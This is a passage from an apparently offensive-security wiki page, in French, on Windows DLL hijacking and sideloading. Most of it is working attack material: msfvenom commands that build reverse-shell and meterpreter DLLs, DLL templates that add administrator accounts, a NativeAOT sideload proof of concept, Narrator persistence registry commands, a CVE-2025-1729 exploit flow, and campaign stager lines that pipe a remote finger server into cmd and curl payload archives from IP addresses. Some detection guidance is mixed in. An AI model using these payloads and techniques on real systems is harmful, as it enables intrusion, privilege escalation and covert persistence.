    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Pourquoi est-ce utile :
- **`<probing privatePath="."/>`** maintient la résolution des assemblies dans le répertoire de l’application, transformant le dossier en une surface de sideloading prévisible.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** déplacent l’exécution vers le code de l’attaquant pendant l’initialisation du CLR, avant que la logique légitime de l’application ne s’exécute.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** peut permettre à une application en confiance totale de charger des assemblies non signés ou altérés sans échec de validation du strong name.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** évite les redirections de stratégie de l’éditeur vers des assemblies plus récents.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** rend la sélection du runtime plus déterministe.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** est particulièrement intéressant, car le **CLR désactive sa propre visibilité ETW** à partir de la configuration, au lieu que l’implant patche `EtwEventWrite` en mémoire.

Schéma opérationnel observé dans des campagnes récentes :
- Étape 1 : dépose `setup.exe`, `setup.exe.config` et des assemblies locales.
- Étape 2 : les copie dans un dossier **de mise à jour AppData** crédible, renomme l’hôte en quelque chose comme `update.exe`, puis le relance via une **tâche planifiée**.
- Étape 3 : vérifie le contexte d’exécution (par exemple, le parent attendu `svchost.exe` provenant du Planificateur de tâches) avant de charger la DLL/export final du RAT.

Pistes de détection :
- Les **exécutables .NET** signés ou autrement légitimes qui s’exécutent avec des fichiers **`.config`** suspects à proximité, dans des emplacements accessibles en écriture par l’utilisateur.
- Les fichiers `.config` contenant **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** ou **`etwEnable enabled="false"`**.
- Les tâches planifiées qui relancent des binaires de mise à jour renommés depuis **`%LOCALAPPDATA%`** ou des répertoires `\bin\update\` propres à une application.
- Les chaînes parent/enfant où une tâche planifiée lance un hôte .NET de confiance qui charge immédiatement des assemblies non fournies par l’éditeur depuis son propre répertoire.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Exceptions à l’ordre de recherche des DLL selon la documentation Windows

Certaines exceptions à l’ordre standard de recherche des DLL sont signalées dans la documentation Windows :

- Lorsqu’une **DLL portant le même nom qu’une DLL déjà chargée en mémoire** est rencontrée, le système contourne la recherche habituelle. Il vérifie plutôt la présence d’une redirection et d’un manifeste avant d’utiliser par défaut la DLL déjà en mémoire. **Dans ce scénario, le système ne recherche pas la DLL**.
- Lorsque la DLL est reconnue comme une **DLL connue** pour la version actuelle de Windows, le système utilise sa version de la DLL connue, ainsi que toutes ses DLL dépendantes, **sans effectuer de recherche**. La clé de registre **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** contient une liste de ces DLL connues.
- Si une **DLL possède des dépendances**, la recherche de ces DLL dépendantes est effectuée comme si elles étaient indiquées uniquement par leurs **noms de module**, que la DLL initiale ait été identifiée ou non au moyen d’un chemin d’accès complet.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Élévation des privilèges

**Prérequis** :

- Identifier un processus qui fonctionne ou fonctionnera avec des **privilèges différents** (mouvement horizontal ou latéral) et auquel il **manque une DLL**.
- S’assurer que l’**accès en écriture** est disponible pour tout **répertoire** dans lequel la **DLL** sera **recherchée**. Il peut s’agir du répertoire de l’exécutable ou d’un répertoire situé dans le chemin système.

Ces conditions préalables sont rares par défaut : les exécutables privilégiés ne présentent généralement pas de dépendances à des DLL manquantes, et les utilisateurs standard ne peuvent normalement pas écrire dans les répertoires du chemin de recherche système. Des environnements mal configurés peuvent néanmoins réunir ces deux conditions.\
Si les prérequis sont remplis, consultez le projet [UACME](https://github.com/hfiref0x/UACME). Bien que son objectif principal soit le contournement de l’UAC, il contient des PoC de DLL hijacking pour des versions spécifiques de Windows qui peuvent souvent être adaptées au répertoire accessible en écriture que vous avez trouvé.

Notez que vous pouvez **vérifier vos permissions dans un dossier** en exécutant :<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Et **vérifiez les permissions de tous les dossiers à l’intérieur de PATH** :

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Vous pouvez également vérifier les imports d’un exécutable et les exports d’une DLL avec :

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Pour un guide complet sur la façon d’**abuser du DLL Hijacking pour élever ses privilèges** avec des permissions d’écriture dans un **dossier du PATH système**, consultez :


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Outils automatisés

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)vérifiera si vous avez des permissions d’écriture sur un dossier quelconque du PATH système.\
D’autres outils automatisés intéressants pour découvrir cette vulnérabilité sont les **fonctions PowerSploit** : _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ et _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Exemple

Si vous trouvez un scénario exploitable, l’une des choses les plus importantes pour réussir à l’exploiter serait de **créer une DLL qui exporte au moins toutes les fonctions que l’exécutable va importer depuis celle-ci**. Quoi qu’il en soit, notez que le DLL Hijacking est utile pour [**passer du niveau d’intégrité moyen au niveau élevé (en contournant l’UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) ou du [**niveau d’intégrité élevé au niveau SYSTEM**](../index.html#from-high-integrity-to-system)**.** Vous trouverez un exemple de **création d’une DLL valide** dans cette étude du DLL Hijacking axée sur le DLL Hijacking à des fins d’exécution : [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
De plus, dans la **section suivante**, vous trouverez quelques **codes DLL de base** qui pourraient être utiles comme **modèles** ou pour créer une **DLL dont certaines fonctions non requises sont exportées**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Création et compilation de DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Proxification de DLL**

En gros, une **DLL proxy** est une DLL capable d’**exécuter votre code malveillant lorsqu’elle est chargée**, mais aussi de **s’exposer** et de **fonctionner** comme **prévu**, en **redirigeant tous les appels vers la véritable bibliothèque**.

Avec l’outil [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) ou [**Spartacus**](https://github.com/Accenture/Spartacus), vous pouvez **indiquer un exécutable et sélectionner la bibliothèque** que vous souhaitez proxifier, puis **générer une DLL proxifiée**, ou **indiquer la DLL** et **générer une DLL proxifiée**.

### **Meterpreter**

**Obtenir un shell inversé (x64) :**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Obtenir un meterpreter (x86) :**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Créer un utilisateur (x86, je n’ai pas vu de version x64) :**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Le vôtre

Dans de nombreux cas, la DLL que vous compilez doit **exporter toutes les fonctions importées par le processus victime**. Si un export requis est manquant, le binaire ne peut pas le résoudre et l’exploit échoue.

<details>
<summary>Modèle de DLL C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Exemple de DLL C++ avec création d’utilisateur</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL C alternative avec point d’entrée de thread</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT avec initialisation déclenchée par l’exportation

Une **bibliothèque partagée .NET NativeAOT** autonome peut être utilisée comme DLL native placée sans implémenter explicitement de `DllMain`. Exportez des méthodes C# statiques avec `[UnmanagedCallersOnly(EntryPoint = "...")]` ; lorsque l’hôte natif appelle l’un de ces points d’entrée générés par le compilateur, NativeAOT initialise le module et une méthode `[ModuleInitializer]` s’exécute avant le corps C# exporté. La sortie ne nécessite pas l’installation séparée du runtime .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

La DLL doit toujours disposer des **noms d’exportation et des signatures compatibles avec l’ABI** que l’hôte sélectionné appelle réellement. Des stubs minimaux peuvent suffire à déclencher l’initialisation, mais l’absence d’exportations peut empêcher le chargement, et une signature incorrecte peut corrompre l’appel. Énumérez les imports de l’hôte et validez le résultat avec `dumpbin /exports payload.dll` avant de renommer la sortie pour lui donner le nom de dépendance attendu par l’hôte.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL exportée NativeAOT minimale</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Configurez le projet en tant que bibliothèque partagée native Windows autonome :<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Placez la DLL renommée à côté de l’exécutable vulnérable copié et lancez l’hôte par le chemin de code qui appelle l’export compatible. Cette approche par initialiseur évite de placer des opérations complexes directement dans `DllMain`, mais les prérequis du sideloading restent inchangés : le chargeur doit résoudre la dépendance par son nom, sélectionner le répertoire de l’application et ne pas la trouver d’abord via KnownDLLs, un module déjà chargé, une redirection SxS ou des indicateurs `LOAD_LIBRARY_SEARCH_*` restrictifs.<sup>[[26]](#references)[[30]](#references)</sup>

Pour des modèles natifs conventionnels, consultez [Charges utiles C pour Windows](../windows-c-payloads.md). Une première étape chargée par sideloading peut ensuite effectuer un [vidage de processus](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), mais il s’agit d’une technique d’injection distincte, et non d’un élément de la résolution de DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Détection : chargements de bibliothèques par usurpation de DLL

Elastic Defend 9.5.0 enrichit un événement de chargement de bibliothèque avec `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` lorsque le fichier chargé n’est pas signé par Microsoft et que son nom de fichier entre en collision avec l’inventaire mis en cache par Elastic des noms de DLL Windows/système. L’inventaire des noms de fichiers, l’analyse de leur emplacement système et de leur signature sont ainsi transférés au capteur du terminal ; la règle EQL principale peut donc être réduite à :<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Considérez l’enrichissement comme un pivot à forte valeur ajoutée plutôt que comme une preuve en soi. Augmentez le niveau de confiance lorsqu’un hôte signé charge la DLL depuis son propre répertoire **accessible en écriture par l’utilisateur**, que la DLL n’est pas signée ou n’est pas fiable, et que `dll.Ext.relative_file_creation_time` indique qu’elle a été créée peu avant son chargement. Limitez les exclusions à la combinaison exacte éditeur + processus hôte + chemin d’installation ; ne supprimez pas globalement les collisions de noms de DLL, car des installateurs et des applications légitimes peuvent fournir des bibliothèques privées portant des noms similaires à ceux du système.<sup>[[26]](#references)</sup>

Sur les capteurs qui ne disposent pas de cet enrichissement, approximez le comportement en corrélant un nom de DLL en collision avec un chemin de chargement non système, une signature Microsoft absente ou non fiable et un intervalle court entre la création du fichier et son chargement. Cela nécessite un inventaire de noms de DLL tenu à jour et des exclusions précises pour `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` et les autres chemins de déploiement approuvés.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Étude de cas : détournement de la DLL de localisation TTS OneCore de Narrator (accessibilité/technologies d’assistance)

Windows Narrator.exe recherche toujours au démarrage une DLL de localisation prévisible et propre à la langue, qui peut être détournée pour exécuter du code arbitraire et assurer la persistance.<sup>[[7]](#references)</sup>

Faits clés
- Chemin de recherche (versions actuelles) : `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Chemin historique (versions plus anciennes) : `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Si une DLL accessible en écriture et contrôlée par un attaquant existe à l’emplacement OneCore, elle est chargée et `DllMain(DLL_PROCESS_ATTACH)` est exécuté. Aucune exportation n’est requise.

Découverte avec Procmon
- Filtre : `Process Name is Narrator.exe` et `Operation is Load Image` ou `CreateFile`.
- Démarrez Narrator et observez la tentative de chargement du chemin ci-dessus.

DLL minimale
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Discrétion OPSEC
- Un détournement naïf fera parler le Narrateur ou mettra l’interface en surbrillance. Pour rester discret, à l’attachement, énumérez les threads du Narrateur, ouvrez le thread principal (`OpenThread(THREAD_SUSPEND_RESUME)`) et suspendez-le avec `SuspendThread` ; poursuivez dans votre propre thread. Consultez le PoC pour le code complet.<sup>[[8]](#references)</sup>

Déclenchement et persistance via la configuration d’Accessibilité
- Contexte utilisateur (HKCU) : `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM) : `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Avec la configuration ci-dessus, le démarrage du Narrateur charge la DLL déposée. Sur le bureau sécurisé (écran de connexion), appuyez sur CTRL+WIN+ENTER pour démarrer le Narrateur ; votre DLL s’exécute en tant que SYSTEM sur le bureau sécurisé.

Exécution SYSTEM déclenchée par RDP (mouvement latéral)
- Autorisez la couche de sécurité RDP classique : `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Connectez-vous à l’hôte en RDP, puis, à l’écran de connexion, appuyez sur CTRL+WIN+ENTER pour lancer le Narrateur ; votre DLL s’exécute en tant que SYSTEM sur le bureau sécurisé.
- L’exécution s’arrête à la fermeture de la session RDP — injectez ou migrez rapidement.

Apportez votre propre outil d’accessibilité (BYOA)
- Vous pouvez cloner une entrée de registre d’un outil d’accessibilité intégré (AT) (par exemple, CursorIndicator), la modifier pour qu’elle pointe vers un binaire ou une DLL arbitraire, l’importer, puis définir `configuration` sur le nom de cet AT. Cela permet d’exécuter du code arbitraire via le framework d’accessibilité.

Remarques
- L’écriture dans `%windir%\System32` et la modification des valeurs HKLM nécessitent des droits d’administrateur.
- Toute la logique de la charge utile peut se trouver dans `DLL_PROCESS_ATTACH` ; aucun export n’est nécessaire.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Étude de cas : CVE-2025-1729 - Élévation de privilèges à l’aide de TPQMAssistant.exe

Ce cas illustre un **détournement fantôme de DLL** dans le menu rapide TrackPoint de Lenovo (`TPQMAssistant.exe`), suivi sous le nom **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Détails de la vulnérabilité

- **Composant** : `TPQMAssistant.exe`, situé dans `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Tâche planifiée** : `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` s’exécute tous les jours à 9 h 30 dans le contexte de l’utilisateur connecté.
- **Autorisations du répertoire** : le répertoire est modifiable par `CREATOR OWNER`, ce qui permet aux utilisateurs locaux d’y déposer des fichiers arbitraires.
- **Comportement de recherche des DLL** : le programme tente d’abord de charger `hostfxr.dll` depuis son répertoire de travail et consigne « NAME NOT FOUND » si le fichier est manquant, indiquant que la recherche dans le répertoire local est prioritaire.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Mise en œuvre de l’exploitation

Un attaquant peut placer un stub malveillant `hostfxr.dll` dans le même répertoire et exploiter l’absence de la DLL pour exécuter du code dans le contexte de l’utilisateur :

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Flux d’attaque

1. En tant qu’utilisateur standard, déposez `hostfxr.dll` dans `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Attendez que la tâche planifiée s’exécute à 9:30 sous le contexte de l’utilisateur actuel.
3. Si un administrateur est connecté au moment de l’exécution de la tâche, la DLL malveillante s’exécute dans la session de l’administrateur avec une intégrité moyenne.
4. Enchaînez des techniques standard de contournement de l’UAC pour élever les privilèges, de l’intégrité moyenne jusqu’aux privilèges SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Étude de cas : Dropper MSI CustomAction + chargement latéral de DLL via un hôte signé (wsc_proxy.exe)

Les acteurs malveillants associent fréquemment des droppers basés sur MSI au chargement latéral de DLL pour exécuter des charges utiles dans un processus signé et fiable.<sup>[[10]](#references)</sup>

Vue d’ensemble de la chaîne
- L’utilisateur télécharge le MSI. Une CustomAction s’exécute silencieusement pendant l’installation graphique (par exemple, LaunchApplication ou une action VBScript) et reconstitue l’étape suivante à partir de ressources intégrées.
- Le dropper écrit un EXE légitime et signé, ainsi qu’une DLL malveillante, dans le même répertoire (exemple de paire : wsc_proxy.exe signé par Avast + wsc.dll contrôlé par l’attaquant).
- Au démarrage de l’EXE signé, l’ordre de recherche des DLL de Windows charge d’abord wsc.dll depuis le répertoire de travail, exécutant le code de l’attaquant sous un processus parent signé (ATT&CK T1574.001).

Analyse du MSI (quoi rechercher)
- Table CustomAction :
  - Recherchez les entrées qui exécutent des fichiers exécutables ou du VBScript. Exemple de modèle suspect : LaunchApplication exécutant en arrière-plan un fichier intégré.
  - Dans Orca (Microsoft Orca.exe), inspectez les tables CustomAction, InstallExecuteSequence et Binary.
- Charges utiles intégrées ou réparties dans le CAB du MSI :
  - Extraction administrative : msiexec /a package.msi /qb TARGETDIR=C:\out
  - Ou utilisez lessmsi : lessmsi x package.msi C:\out
  - Recherchez plusieurs petits fragments qui sont concaténés et déchiffrés par une CustomAction VBScript. Flux courant :

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Chargement latéral pratique avec wsc_proxy.exe
- Déposez ces deux fichiers dans le même dossier :
  - wsc_proxy.exe : hôte légitime signé (Avast). Le processus tente de charger wsc.dll depuis son répertoire en utilisant son nom.
  - wsc.dll : DLL de l’attaquant. Si aucune fonction exportée spécifique n’est requise, DllMain peut suffire ; sinon, créez une DLL proxy et transférez les appels aux fonctions exportées requises vers la bibliothèque légitime tout en exécutant la charge utile dans DllMain.
- Créez une charge utile minimale pour la DLL :

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Pour les exigences d’export, utilisez un framework de proxy (par exemple DLLirant/Spartacus) afin de générer une DLL de transfert qui exécute également votre payload.

- Cette technique repose sur la résolution des noms de DLL par le binaire hôte. Si l’hôte utilise des chemins absolus ou des indicateurs de chargement sécurisé (par exemple LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), le détournement peut échouer.
- KnownDLLs, SxS et les exports transférés peuvent influer sur l’ordre de priorité et doivent être pris en compte lors du choix du binaire hôte et de l’ensemble d’exports.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Triades signées + payloads chiffrés (étude de cas ShadowPad)

Check Point a décrit comment Ink Dragon déploie ShadowPad à l’aide d’une **triade de trois fichiers** pour se fondre dans des logiciels légitimes tout en conservant le payload principal chiffré sur le disque :<sup>[[12]](#references)</sup>

1. **EXE hôte signé** – les éditeurs tels qu’AMD, Realtek ou NVIDIA sont détournés (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Les attaquants renomment l’exécutable pour lui donner l’apparence d’un binaire Windows (par exemple `conhost.exe`), mais la signature Authenticode reste valide.
2. **DLL de chargement malveillante** – déposée à côté de l’EXE sous un nom attendu (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). La DLL est généralement un binaire MFC obfusqué avec le framework ScatterBrain ; son seul rôle est de localiser le blob chiffré, de le déchiffrer et de mapper ShadowPad de manière réflexive.
3. **Blob de payload chiffré** – souvent stocké sous le nom `<name>.tmp` dans le même répertoire. Après avoir mappé en mémoire le payload déchiffré, le chargeur supprime le fichier TMP afin de détruire les preuves forensiques.

Notes sur les tactiques :

* Renommer l’EXE signé (tout en conservant le `OriginalFileName` d’origine dans l’en-tête PE) lui permet de se faire passer pour un binaire Windows tout en conservant la signature de l’éditeur. Reproduisez donc l’habitude d’Ink Dragon de déposer des binaires ressemblant à `conhost.exe`, mais qui sont en réalité des utilitaires AMD/NVIDIA.
* Puisque l’exécutable reste approuvé, la plupart des contrôles de liste d’autorisation exigent uniquement que votre DLL malveillante se trouve à côté. Concentrez-vous sur la personnalisation de la DLL de chargement ; le parent signé peut généralement s’exécuter sans modification.
* Le déchiffreur de ShadowPad s’attend à ce que le blob TMP se trouve à côté du chargeur et soit accessible en écriture afin de pouvoir mettre le fichier à zéro après le mappage. Gardez le répertoire accessible en écriture jusqu’au chargement du payload ; une fois celui-ci en mémoire, le fichier TMP peut être supprimé sans risque pour l’OPSEC.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Chaîne de chargement latéral utilisant un stager LOLBAS et une archive préparée (finger → tar/curl → WMI)

Les opérateurs associent le chargement latéral de DLL aux LOLBAS afin que le seul artefact personnalisé sur le disque soit la DLL malveillante placée à côté de l’EXE approuvé :<sup>[[1]](#references)</sup>

- **Chargeur de commandes distant (Finger) :** PowerShell masqué lance `cmd.exe /c`, récupère les commandes auprès d’un serveur Finger et les transmet par canal à `cmd` :

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` récupère du texte via TCP/79 ; `| cmd` exécute la réponse du serveur, ce qui permet aux opérateurs de faire tourner la seconde étape côté serveur.

- **Téléchargement/extraction intégrés :** téléchargez une archive avec une extension anodine, décompressez-la et placez la cible de chargement latéral ainsi que la DLL dans un dossier `%LocalAppData%` aléatoire :

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` masque la progression et suit les redirections ; `tar -xf` utilise l’outil tar intégré à Windows.

- **Lancement via WMI/CIM :** Démarrez l’EXE via WMI afin que la télémétrie indique un processus créé par CIM pendant qu’il charge la DLL placée dans le même répertoire :

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Fonctionne avec des binaires qui privilégient les DLL locales (p. ex., `intelbq.exe`, `nearby_share.exe`) ; la charge utile (p. ex., Remcos) s’exécute sous le nom de confiance.

- **Chasse aux menaces :** déclencher une alerte sur `forfiles` lorsque `/p`, `/m` et `/c` apparaissent ensemble ; cette combinaison est rare en dehors des scripts d’administration.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Étude de cas : dropper NSIS + chargement latéral de Bitdefender Submission Wizard (Chrysalis)

Une intrusion récente de Lotus Blossom a abusé d’une chaîne de mise à jour de confiance pour livrer un dropper empaqueté avec NSIS, qui a déployé un chargement latéral de DLL ainsi que des charges utiles entièrement exécutées en mémoire.<sup>[[13]](#references)</sup>

Déroulement des techniques
- `update.exe` (NSIS) crée `%AppData%\Bluetooth`, le marque comme **HIDDEN**, dépose un Bitdefender Submission Wizard renommé `BluetoothService.exe`, une DLL malveillante `log.dll` et un blob chiffré `BluetoothService`, puis lance l’EXE.
- L’EXE hôte importe `log.dll` et appelle `LogInit`/`LogWrite`. `LogInit` charge le blob via mmap ; `LogWrite` le déchiffre avec un flux personnalisé basé sur un LCG (constantes **0x19660D** / **0x3C6EF35F**, matériel de clé dérivé d’un hachage précédent), écrase le tampon avec du shellcode en clair, libère les données temporaires et lui transfère l’exécution.
- Pour éviter une IAT, le chargeur résout les API en hachant les noms des exports à l’aide de **FNV-1a, valeur de base 0x811C9DC5 + nombre premier 0x1000193**, puis en appliquant un avalanche de type Murmur (**0x85EBCA6B**) et en comparant les résultats aux hachages cibles salés.

Shellcode principal (Chrysalis)
- Déchiffre un module principal de type PE en répétant des opérations d’addition/XOR/soustraction avec la clé `gQ2JR&9;` sur cinq passes, puis charge dynamiquement `Kernel32.dll` → `GetProcAddress` pour achever la résolution des imports.
- Reconstruit les chaînes de noms de DLL à l’exécution au moyen de transformations de rotation de bits/XOR par caractère, puis charge `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Utilise un deuxième résolveur qui parcourt **PEB → InMemoryOrderModuleList**, analyse chaque table d’exports par blocs de 4 octets avec un mélange de type Murmur, et ne recourt à `GetProcAddress` qu’en cas d’échec de la recherche du hachage.

Configuration intégrée et C2
- La configuration se trouve dans le fichier `BluetoothService` déposé, à **l’offset 0x30808** (taille **0x980**), et est déchiffrée avec RC4 à l’aide de la clé `qwhvb^435h&*7`, révélant l’URL C2 et le User-Agent.
